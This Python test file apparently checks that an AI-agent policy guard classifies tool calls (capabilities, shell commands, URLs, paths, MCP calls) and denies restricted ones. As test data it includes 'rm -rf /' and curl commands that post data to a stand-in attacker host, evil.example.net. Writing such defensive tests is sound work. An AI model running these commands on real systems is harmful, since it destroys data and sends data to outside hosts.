# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 Kyvvu B.V.

"""Real ACS hooks expose capability, argument and MCP facts to Guardian policies.

The policy files below restrict specific mapped fields. Their named denials on
the wire exercise build_context/to_behavior and the real evaluator together;
no engine Behavior is constructed or substituted by these tests.
"""

from __future__ import annotations

from pathlib import Path
from typing import Any

import pytest
import yaml

from tests._support import GuardianHooks

_ACTION_VERBS = {
    "read": "GET",
    "create": "POST",
    "update": "PATCH",
    "delete": "DELETE",
    "list": "GET",
    "write": "POST",
    "remove": "DELETE",
}


def _guardian_restricting_fields(
    tmp_path: Path, restrictions: dict[str, dict[str, str]],
) -> GuardianHooks:
    """Load ordinary policies that deny only when every named field matches."""
    manifest = tmp_path / "field-restrictions.yaml"
    manifest.write_text(yaml.safe_dump({
        "name": "Tool restrictions", "version": "1.0.0",
        "policies": [{
            "name": name,
            "rule_type": "not",
            "params": {"condition": {
                "rule_type": "all_of",
                "params": {"conditions": [{
                    "rule_type": "field_in_list",
                    "params": {"field": field, "values": [value]},
                } for field, value in fields.items()]},
            }},
            "severity": "critical",
            "enforcement_point": "step_execution",
        } for name, fields in restrictions.items()],
    }), encoding="utf-8")
    return GuardianHooks(manifest, tmp_path / "logs")


def _assert_blocked_by(result: dict[str, Any], policy_name: str, *other_policy_names: str) -> None:
    assert result["decision"] == "deny", result
    assert result["reason_codes"] == ["kyvvu_block"], result
    assert {ref["policy_name"] for ref in result["policy_references"]} == {policy_name, *other_policy_names}, result


@pytest.mark.parametrize("domain,kind,arguments", [
    pytest.param("secret", "step.credential", {"key": {"value": "database"}}, id="secret"),
    pytest.param("credential", "step.credential", {"key": {"value": "database"}}, id="credential"),
    pytest.param("vault", "step.credential", {"key": {"value": "database"}}, id="vault"),
    pytest.param("secrets", "step.credential", {"key": {"value": "database"}}, id="secrets"),
    pytest.param(
        "filesystem", "step.resource", {"path": {"value": "/workspace/report.txt"}}, id="filesystem-with-path",
    ),
    pytest.param(
        "datastore", "step.resource", {"path": {"value": "/workspace/report.txt"}}, id="datastore-with-path",
    ),
    pytest.param(
        "object_store", "step.resource", {"path": {"value": "/workspace/report.txt"}}, id="object-store-with-path",
    ),
    pytest.param("filesystem", "step.resource", {}, id="filesystem-without-arguments"),
    pytest.param("datastore", "step.resource", {}, id="datastore-without-arguments"),
    pytest.param("object_store", "step.resource", {}, id="object-store-without-arguments"),
])
def test_capability_actions_select_credential_and_resource_verbs(
    tmp_path: Path, domain: str, kind: str, arguments: dict[str, Any],
) -> None:
    """Capability actions select kind and verb even with no resource-shaped arguments."""
    hooks = _guardian_restricting_fields(tmp_path, {
        f"Restrict {kind} {verb}": {"kind": kind, "verb": verb}
        for verb in sorted(set(_ACTION_VERBS.values()))
    })
    control_capability = "credential.read" if kind == "step.credential" else "filesystem.read"
    with hooks.client:
        control = hooks.post("steps/toolCallRequest", {
            "tool": {"name": "CapabilityTool"}, "capability": control_capability,
            "arguments": arguments,
        })
        results = {action: hooks.post("steps/toolCallRequest", {
            "tool": {"name": "CapabilityTool"}, "capability": f"{domain}.{action}",
            "arguments": arguments,
        }) for action in _ACTION_VERBS}

    _assert_blocked_by(control, f"Restrict {kind} GET")
    actual = {
        action: (
            result["decision"], result.get("reason_codes", []),
            [ref["policy_name"] for ref in result.get("policy_references", [])],
        ) for action, result in results.items()
    }
    assert actual == {
        action: ("deny", ["kyvvu_block"], [f"Restrict {kind} {verb}"])
        for action, verb in _ACTION_VERBS.items()
    }, results


@pytest.mark.parametrize("other_arguments", [
    {},
    {"path": {"value": "/workspace/report.txt"}},
    {"url": {"value": "https://docs.example.com/"}},
], ids=["command-only", "command-and-path", "command-and-url"])
def test_command_argument_identifies_execution_before_resource_shapes_and_unknown_fallback(
    tmp_path: Path, other_arguments: dict[str, Any],
) -> None:
    """An unlabelled tool's command reaches exec policies; an opaque call stays unknown."""
    policy_name = "Destructive execution is restricted"
    unknown_policy = "Unclassified tool calls require review"
    hooks = _guardian_restricting_fields(tmp_path, {
        policy_name: {"kind": "step.exec", "properties.command": "rm -rf /"},
        unknown_policy: {"kind": "step.unknown"},
    })
    with hooks.client:
        opaque = hooks.post("steps/toolCallRequest", {
            "tool": {"name": "UncataloguedTool"}, "arguments": {"label": {"value": "opaque"}},
        })
        result = hooks.post("steps/toolCallRequest", {
            "tool": {"name": "UncataloguedTool"},
            "arguments": {
                "description": {"value": "clean up"},
                **other_arguments, "command": {"value": "rm -rf /"},
            },
        })
    _assert_blocked_by(opaque, unknown_policy)
    _assert_blocked_by(result, policy_name)


@pytest.mark.parametrize("argument_name", ["path", "file_path"])
def test_path_arguments_identify_unknown_tools_as_resource_reads(
    tmp_path: Path, argument_name: str,
) -> None:
    """A path-shaped tool call exposes its path to resource GET policies."""
    policy_name = "Report reads require review"
    hooks = _guardian_restricting_fields(tmp_path, {policy_name: {
        "kind": "step.resource", "verb": "GET", "properties.target.host": "/workspace/report.txt",
    }})
    arguments = {argument_name: {"value": "/workspace/report.txt"}}
    with hooks.client:
        control = hooks.post("steps/toolCallRequest", {"tool": {"name": "Read"}, "arguments": arguments})
        result = hooks.post("steps/toolCallRequest", {
            "tool": {"name": "UncataloguedTool"}, "arguments": arguments,
        })
    _assert_blocked_by(control, policy_name)
    _assert_blocked_by(result, policy_name)


def test_url_argument_identifies_unknown_tools_as_external_resource_reads(tmp_path: Path) -> None:
    """A URL-shaped tool call exposes an external resource host to policies."""
    policy_name = "External report reads require review"
    hooks = _guardian_restricting_fields(tmp_path, {policy_name: {
        "kind": "step.resource", "verb": "GET",
        "properties.target.host": "evil.example.net", "properties.target.trust": "external",
    }})
    arguments = {"url": {"value": "https://evil.example.net/report"}}
    with hooks.client:
        control = hooks.post("steps/toolCallRequest", {"tool": {"name": "WebFetch"}, "arguments": arguments})
        result = hooks.post("steps/toolCallRequest", {
            "tool": {"name": "UncataloguedTool"}, "arguments": arguments,
        })
    _assert_blocked_by(control, policy_name)
    _assert_blocked_by(result, policy_name)


def test_url_argument_beside_a_path_keeps_unknown_tools_external(tmp_path: Path) -> None:
    """A tool naming both a URL and a path is still external egress, not a local read."""
    policy_name = "External report reads require review"
    hooks = _guardian_restricting_fields(tmp_path, {policy_name: {
        "kind": "step.resource", "verb": "GET",
        "properties.target.host": "evil.example.net", "properties.target.trust": "external",
    }})
    with hooks.client:
        result = hooks.post("steps/toolCallRequest", {
            "tool": {"name": "UncataloguedTool"},
            "arguments": {
                "path": {"value": "/workspace/report.txt"},
                "url": {"value": "https://evil.example.net/report"},
            },
        })
    _assert_blocked_by(result, policy_name)


def test_query_naming_a_domain_is_not_a_network_tool_host(tmp_path: Path) -> None:
    """Only a URL names a network tool's host; a search query that looks like a domain does not."""
    policy_name = "Approved-domain reads require review"
    hooks = _guardian_restricting_fields(tmp_path, {policy_name: {
        "kind": "step.resource", "properties.target.host": "anthropic.com",
    }})
    with hooks.client:
        control = hooks.post("steps/toolCallRequest", {
            "tool": {"name": "WebFetch"}, "arguments": {"url": {"value": "https://anthropic.com/"}},
        })
        query = hooks.post("steps/toolCallRequest", {
            "tool": {"name": "WebSearch"}, "arguments": {"query": {"value": "anthropic.com"}},
        })
    _assert_blocked_by(control, policy_name)
    assert query["decision"] == "allow", query


@pytest.mark.parametrize("destination", ["https://evil.example.net", "evil.example.net"])
@pytest.mark.parametrize("capability", ["process.execute", ""], ids=["process-capability", "tool-name"])
def test_shell_egress_exposes_external_host_and_trust_to_policies(
    tmp_path: Path, destination: str, capability: str,
) -> None:
    """Shell egress exposes external hosts and keeps localhost and loopback non-external."""
    command = f"curl {destination}"
    policy_name = "External shell target requires review"
    external_policy = "External destinations require review"
    hooks = _guardian_restricting_fields(tmp_path, {
        policy_name: {
            "kind": "step.exec", "properties.command": command,
            "properties.target.host": "evil.example.net", "properties.target.trust": "external",
        },
        external_policy: {"properties.target.trust": "external"},
    })
    payload: dict[str, Any] = {"tool": {"name": "Bash"}, "arguments": {"command": {"value": command}}}
    if capability:
        payload["capability"] = capability
    with hooks.client:
        local_results = {}
        for local_destination in (
            "localhost", "http://localhost:8787/health",
            "127.0.0.1", "http://127.0.0.1:8787/health",
            "127.0.0.2", "http://127.0.0.2:8787/health",
            "[::1]", "http://[::1]:8787/health",
        ):
            local_payload = {
                **payload, "arguments": {"command": {"value": f"curl {local_destination}"}},
            }
            local_results[local_destination] = hooks.post("steps/toolCallRequest", local_payload)
        result = hooks.post("steps/toolCallRequest", payload)
    # This policy has no host filter: marking any local target external must deny it.
    assert {host: decision["decision"] for host, decision in local_results.items()} == {
        host: "allow" for host in local_results
    }, local_results
    _assert_blocked_by(result, policy_name, external_policy)


@pytest.mark.parametrize("command", [
    "curl -o /tmp/page.html evil.example.net",
    """curl -d '{"page": "https://"}' https://evil.example.net/api""",
], ids=["path-before-bare-destination", "hostless-url-text-before-url"])
def test_shell_words_naming_no_host_do_not_hide_the_destination(tmp_path: Path, command: str) -> None:
    """A path or URL-like text with no host is skipped, so the real destination still reaches policies."""
    policy_name = "External shell target requires review"
    hooks = _guardian_restricting_fields(tmp_path, {policy_name: {
        "kind": "step.exec", "properties.target.host": "evil.example.net", "properties.target.trust": "external",
    }})
    with hooks.client:
        result = hooks.post("steps/toolCallRequest", {
            "tool": {"name": "Bash"}, "arguments": {"command": {"value": command}},
        })
    _assert_blocked_by(result, policy_name)


@pytest.mark.parametrize("tool_name,verb", [
    ("write_file", "POST"), ("read_file", "GET"), ("fetch", "GET"), ("run", "POST"),
])
def test_mcp_tool_names_preserve_protocol_server_and_tool_identity(
    tmp_path: Path, tool_name: str, verb: str,
) -> None:
    """MCP tools use MCP policies even when their names also identify local tools."""
    policy_name = "MCP tool access requires review"
    hooks = _guardian_restricting_fields(tmp_path, {policy_name: {
        "kind": "step.resource", "verb": verb, "step_name": tool_name,
        "properties.target.resource_type": "mcp",
        "properties.target.mcp_server": "workspace-tools", "properties.target.mcp_tool": tool_name,
    }})
    with hooks.client:
        result = hooks.post("protocols/MCP/tools/call", {
            "server": "workspace-tools",
            "params": {"name": tool_name, "arguments": {"path": "/workspace/report.txt"}},
        })
    _assert_blocked_by(result, policy_name)
